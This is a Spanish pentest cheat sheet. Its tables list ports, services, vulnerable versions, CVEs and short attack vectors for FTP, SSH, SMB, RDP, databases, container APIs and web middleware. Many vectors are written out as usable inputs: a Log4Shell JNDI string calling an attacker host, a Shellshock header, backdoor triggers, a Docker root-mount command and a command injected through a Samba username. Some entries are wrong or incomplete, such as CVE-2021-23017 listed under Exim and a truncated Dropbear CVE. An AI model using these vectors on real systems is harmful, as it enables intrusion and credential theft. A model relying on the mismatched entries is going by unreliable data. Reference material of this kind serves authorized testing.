---
tags: [pentest, servicios, versiones, cve, tabla, puertos]
---

# 01 - Tabla Maestra de Servicios Vulnerables

Referencia rápida **puerto → servicio → versión vulnerable → CVE / nombre → vector**. Los enlaces llevan al playbook con comandos de detección y explotación en laboratorio. Las versiones se refieren a la rama vulnerable documentada públicamente; **comprueba siempre el banner real** (`nmap -sV`, `--version-intensity 9`).

## 1. Acceso remoto y servicios clásicos

| Puerto | Servicio | Versión vulnerable | CVE / Nombre | Vector resumido | Playbook |
|---|---|---|---|---|---|
| 21/TCP | vsftpd | **2.3.4** | CVE-2011-2523 (backdoor `:)`, puerto 6200) | Usuario con `:)`, `nc TARGET 6200` → root shell | [[02 - FTP SSH Telnet SMTP DNS]] |
| 21/TCP | ProFTPD | **1.3.5** | CVE-2015-3306 (`mod_copy`) | `SITE CPFR`/`SITE CPTO` copia `/etc/shadow` a webroot | [[02 - FTP SSH Telnet SMTP DNS]] |
| 21/TCP | ProFTPD | **1.3.3c** | CVE-2010-4221 (backdoor) | Cualquier usuario + cadena `ACIDBITCHEZ` → root | [[02 - FTP SSH Telnet SMTP DNS]] |
| 21/TCP | FTP anónimo | cualquier | Config insegura | Login `anonymous`/`anonymous@`, lectura/escritura | [[02 - FTP SSH Telnet SMTP DNS]] |
| **22/TCP** | **OpenSSH (Alpine/musl, sin PAM)** | **< 10.6p2** | **CVE-2026-123158 "sshole"** | **Contraseña 257–1024 B (300 `A`s) en cuenta `*` → login sin contraseña** | [[06 - SSHole CVE-2026-123158 Alpine]] |
| 22/TCP | OpenSSH (glibc) | **8.5p1 – 9.7p1** | CVE-2024-6387 "regreSSHion" | Race condition en `SIGALRM` → RCE como root | [[02 - FTP SSH Telnet SMTP DNS]] |
| 22/TCP | OpenSSH | ≤ 7.2 (con `UseLogin yes`) | CVE-2016-6210 / config | Enumeración de usuarios por timing / login | [[02 - FTP SSH Telnet SMTP DNS]] |
| 22/TCP | libssh | **0.6.0 – 0.8.3** | CVE-2018-10933 | `SSH_MSG_USERAUTH_SUCCESS` sin autenticar → shell | [[02 - FTP SSH Telnet SMTP DNS]] |
| 22/TCP | Dropbear | ≤ 2018.76 (config) | CVE-2018-... / brute | Fuerza bruta / autorización por claves débiles | [[02 - FTP SSH Telnet SMTP DNS]] |
| 23/TCP | Telnet | cualquier | Cleartext | Credenciales en texto plano + brute force | [[02 - FTP SSH Telnet SMTP DNS]] |
| 25/587 | OpenSMTPD | **OpenBSD 6.6** | CVE-2020-7247 | `MAIL FROM:` con `;...` → ejecución de comandos | [[02 - FTP SSH Telnet SMTP DNS]] |
| 25/TCP | Sendmail | **8.13.8** (Metasploitable) | CVE-2002-0005 / config | `smtp-user-enum -M VRFY`, relay abierto | [[02 - FTP SSH Telnet SMTP DNS]] |
| 25/TCP | Exim | **< 4.90.1** | CVE-2018-6789 | Heap overflow pre-auth en `b64decode` → RCE | [[02 - FTP SSH Telnet SMTP DNS]] |
| 25/TCP | Exim | **< 4.94.2** | CVE-2021-23017 | Out-of-bounds write en resolución DNS → RCE | [[02 - FTP SSH Telnet SMTP DNS]] |
| 53/UDP | dnsmasq | **< 2.78** | CVE-2017-14493 | Stack overflow en DHCP DHCPv6 → RCE | [[02 - FTP SSH Telnet SMTP DNS]] |
| 53/TCP | BIND / DNS | config insegura | AXFR abierto | `dig @TARGET AXFR DOMAIN` → zona completa | [[02 - FTP SSH Telnet SMTP DNS]] |
| 6667/TCP | UnrealIRCd | **3.2.8.1** | CVE-2010-2075 (backdoor) | `DEBUG` antes del login → root shell | [[02 - FTP SSH Telnet SMTP DNS]] |
| 512–514 | rlogin/rsh | config `rhosts` | Confianza RPC | `.rhosts` / `/etc/hosts.equiv` → shell sin pass | [[02 - FTP SSH Telnet SMTP DNS]] |

## 2. Windows, Samba, escritorio remoto y SNMP

| Puerto | Servicio | Versión vulnerable | CVE / Nombre | Vector resumido | Playbook |
|---|---|---|---|---|---|
| **445/TCP** | SMB (Windows) | Win 7/8/8.1/2008/2012 sin MS17-010 | **CVE-2017-0144 "EternalBlue"** | Exploit SMBv1 → SYSTEM (labs) | [[03 - SMB RDP VNC SNMP NFS]] |
| 445/TCP | SMB (Windows) | **Win 10 1903/1909** | CVE-2020-0796 "SMBGhost" | Compresión SMBv3 → RCE / BSOD | [[03 - SMB RDP VNC SNMP NFS]] |
| 139/445 | SMB (Windows) | Win XP/2000/2003 | CVE-2008-4250 "MS08-067" | Path canonicalization → SYSTEM | [[03 - SMB RDP VNC SNMP NFS]] |
| 445/TCP | Samba | **3.0.20** (Metasploitable) | CVE-2007-2447 `usermap_script` | `username = "; command"` → root | [[03 - SMB RDP VNC SNMP NFS]] |
| 445/TCP | Samba | **3.5.0 – 4.5.9** | CVE-2017-7494 "SambaCry" | `is_known_pipename` carga `.so` remoto | [[03 - SMB RDP VNC SNMP NFS]] |
| **3389/TCP** | RDP | Win 7/2008 R2/8/8.1/2012 R2 | **CVE-2019-0708 "BlueKeep"** | Pre-auth RCE sin credenciales | [[03 - SMB RDP VNC SNMP NFS]] |
| 3389/TCP | RDP | Win 10 1803/1809/1903 | CVE-2019-1181/1182 "DejaBlue" | Pre-auth RCE | [[03 - SMB RDP VNC SNMP NFS]] |
| 3389/TCP | RDP (CredSSP) | parches antiguos | CVE-2018-0886 | MitM de credenciales (`mimikatz`) | [[03 - SMB RDP VNC SNMP NFS]] |
| 5900/TCP | RealVNC | **4.1.1** | CVE-2006-2369 | Bypass de autenticación / contraseña débil | [[03 - SMB RDP VNC SNMP NFS]] |
| 5900/TCP | TigerVNC / VeNCrypt | **< 1.12.1** | CVE-2022-23613 | Null-pointer → DoS / info leak | [[03 - SMB RDP VNC SNMP NFS]] |
| 161/UDP | net-snmp / SNMPv1/v2c | community `public`/`private` | Config insegura | `snmpwalk` disclosing users, processes, RO/RW | [[03 - SMB RDP VNC SNMP NFS]] |
| 2049/TCP | NFSv3/v4 | `no_root_squash`, export `*`, sin auth | Config insegura | `showmount -e` + montar y escribir como root | [[03 - SMB RDP VNC SNMP NFS]] |
| 623/UDP | IPMI 2.0 | Cipher Suite 0 | CVE-2013-4782 / config | Hash PMK offline → auth bypass | [[03 - SMB RDP VNC SNMP NFS]] |
| 1099/TCP | Java RMI | registry sin filtro | Deserialización insegura | `rmi` gadget → RCE | [[03 - SMB RDP VNC SNMP NFS]] |
| 3632/TCP | **distccd** | **2.18.3** (Metasploitable) | CVE-2004-2687 | Comando arbitrario en `DISTCCD` args → root | [[03 - SMB RDP VNC SNMP NFS]] |

## 3. Bases de datos, cachés y APIs de infraestructura

| Puerto | Servicio | Versión vulnerable | CVE / Nombre | Vector resumido | Playbook |
|---|---|---|---|---|---|
| **6379/TCP** | Redis | sin `requirepass` / `protected-mode no` | Config insegura | `CONFIG SET dir`, `dbfilename`, `SLAVEOF` → RCE | [[04 - Bases de Datos y Cache]] |
| 6379/TCP | Redis (Debian/Ubuntu) | **< 5.0.14 / < 6.0.16** | CVE-2022-0543 | Escape de sandbox Lua vía `package.loadlib` | [[04 - Bases de Datos y Cache]] |
| 11211/TCP/UDP | Memcached | **< 1.5.36** (UDP habilitado) | CVE-2018-1000115 | Amplificación UDP + lectura sin auth | [[04 - Bases de Datos y Cache]] |
| 27017/TCP | MongoDB | **≤ 3.6 sin auth** / `bindIp 0.0.0.0` | Config insegura | Acceso directo, dump/delete, inyección `$where` | [[04 - Bases de Datos y Cache]] |
| 9200/TCP | Elasticsearch | **1.3.x–1.4.x** | CVE-2015-1427 | Groovy script → RCE | [[04 - Bases de Datos y Cache]] |
| 9200/TCP | Elasticsearch | **1.2.x** | CVE-2014-3120 | Dynamic script → RCE | [[04 - Bases de Datos y Cache]] |
| 5432/TCP | PostgreSQL | **< 9.3.1** / `COPY PROGRAM` | CVE-2019-9193 | Superuser `COPY ... TO PROGRAM` → RCE | [[04 - Bases de Datos y Cache]] |
| 3306/TCP | MySQL / MariaDB | `FILE` + `CREATE FUNCTION` | UDF / `secure_file_priv` | Subir `.so` y registrar UDF → RCE | [[04 - Bases de Datos y Cache]] |
| 1433/TCP | MSSQL | `xp_cmdshell` habilitado | Config / privileges | `EXEC xp_cmdshell '...'` → SYSTEM | [[04 - Bases de Datos y Cache]] |
| 5984/TCP | Apache CouchDB | **< 1.7.2 / < 2.1.1** | CVE-2017-12635 + 12636 | Crear admin vía JSON duplicado + RCE | [[04 - Bases de Datos y Cache]] |
| 5672/15672 | RabbitMQ | default `guest:guest` | Config insegura | Management API → colas/secretos | [[04 - Bases de Datos y Cache]] |
| 2181/TCP | ZooKeeper | sin ACL (`world:anyone`) | Config insegura | `zkCli.sh` lectura/escritura de nodos | [[04 - Bases de Datos y Cache]] |
| 8983/TCP | Apache Solr | **< 7.1** / ConfigSet API | CVE-2017-12629 | `RunExecutableListener` / XXE → RCE | [[04 - Bases de Datos y Cache]] |
| **2375/TCP** | Docker API | sin TLS | Config insegura | `docker -H tcp://TARGET:2375 run -v /:/host ...` → root | [[04 - Bases de Datos y Cache]] |
| 6443/8080 | Kubernetes API | anon-auth / `system:masters` | CVE-2018-1002105 / config | `kubectl --insecure-skip-tls-verify` → cluster admin | [[04 - Bases de Datos y Cache]] |
| 10250/TCP | kubelet API | `--anonymous-auth=true` | Config insegura | `/exec` / `/pods` → RCE en nodos | [[04 - Bases de Datos y Cache]] |

## 4. Web, middleware y appliances

| Puerto | Servicio | Versión vulnerable | CVE / Nombre | Vector resumido | Playbook |
|---|---|---|---|---|---|
| 8080/TCP | Apache Tomcat | **7.0.0–7.0.79 / 8.0 / 9.0.0.M1–M27** (`readonly=false`) | CVE-2017-12615 | `PUT /shell.jsp/` → webshell | [[05 - Web Servidores y Aplicaciones]] |
| 8080/TCP | Tomcat Manager | default `tomcat:s3cret` | Weak credentials | Deploy WAR (`msfvenom -f war`) | [[05 - Web Servidores y Aplicaciones]] |
| 8080/TCP | Jenkins | `Allow anonymous read access` / sin auth | Config insegura | `/script` Groovy console → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 8080/9990 | JBoss / WildFly | **JBoss 4.x/5.x/6.x** | CVE-2010-0738 / deploy | `/jmx-console`, `/web-console` → WAR deploy | [[05 - Web Servidores y Aplicaciones]] |
| 7001/TCP | Oracle WebLogic | **10.3.6 / 12.1.3 / 12.2.1.x** | CVE-2017-10271 | `wls-wsat` XMLDecoder → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 7001/TCP | Oracle WebLogic | **12.1.3 / 12.2.1.3 / 14.1.1.0** | CVE-2023-21839 | IIOP/T3 unauthenticated RCE | [[05 - Web Servidores y Aplicaciones]] |
| 80/443 | Apache Struts | **2.3.5–2.3.31, 2.5–2.5.10** | CVE-2017-5638 | `Content-Type: %{#res=...}` OGNL → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 80/443 | Spring Framework | **< 5.3.18 / < 5.2.20** (Tomcat) | CVE-2022-22965 "Spring4Shell" | Data binding `class.module.classLoader` → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 80/443 | Apache HTTPD | **2.4.49 / 2.4.50** | CVE-2021-41773 / 42013 | Path traversal + RCE (mod_cgi) | [[05 - Web Servidores y Aplicaciones]] |
| 80/443 | Apache HTTPD + CGI | bash < 4.4 | CVE-2014-6271 "Shellshock" | `User-Agent: () { :; }; /bin/bash -c ...` | [[05 - Web Servidores y Aplicaciones]] |
| 80/443/8080 | Log4j 2 | **2.0-beta9 – 2.14.1** | CVE-2021-44228 "Log4Shell" | `${jndi:ldap://ATTACKER/a}` → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 9000/TCP | PHP-FPM + nginx | **PHP 7.x < 7.4.8 / 8.x < 8.0.13** (config vulnerable) | CVE-2019-11043 | `fastcgi_split_path_info` underflow → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 443/TCP | MS Exchange | **2013/2016/2019** | CVE-2021-26855 "ProxyLogon" | SSRF → OWA RCE | [[05 - Web Servidores y Aplicaciones]] |
| 443/TCP | MS Exchange | **2013/2016/2019** | CVE-2021-34473/34523/31207 "ProxyShell" | Pre-auth PS→Remoting → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 443/TCP | Citrix ADC/Gateway | **< 13.0.47.24 / 12.1.60.30** | CVE-2019-19781 | `/vpns/../networkconfig.xml` → RCE | [[05 - Web Servidores y Aplicaciones]] |
| 443/TCP | FortiOS SSL-VPN | **5.6.3–5.6.14 / 6.0–6.0.4** | CVE-2018-13379 | `/remote/fgt_lang` path traversal → credenciales | [[05 - Web Servidores y Aplicaciones]] |
| 443/TCP | VMware vCenter | **6.5/6.7/7.0 pre-corregido** | CVE-2021-21972 | `/ui/vropspluginui/upload` → WAR RCE | [[05 - Web Servidores y Aplicaciones]] |
| 8090/TCP | Atlassian Confluence | **< 7.4.17 / < 8.3.3** | CVE-2022-26134 | OGNL en URI → RCE sin auth | [[05 - Web Servidores y Aplicaciones]] |
| 80/443 | WordPress | core/plugins desactualizados | múltiples | `wpscan` → enumeración + CVE de plugin | [[05 - Web Servidores y Aplicaciones]] |
| 123/UDP | NTPd | **< 4.2.7p26** (`monlist`) | CVE-2013-5211 | Amplificación DDoS / info de clientes | [[03 - SMB RDP VNC SNMP NFS]] |

## Leyenda de impacto

- **RCE**: ejecución remota de código (con o sin autenticación).
- **Auth bypass**: el servicio concede acceso sin credenciales válidas.
- **LFI/RFI**: inclusión de archivos locales/remotos.
- **Config**: no es un CVE de software, sino una configuración insegura (a menudo el vector más común).

> Los playbooks usan **placeholders** (`TARGET`, `ATTACKER_IP`, `USER`, `PASSWORD`). Ningún comando debe ejecutarse fuera de un entorno autorizado.
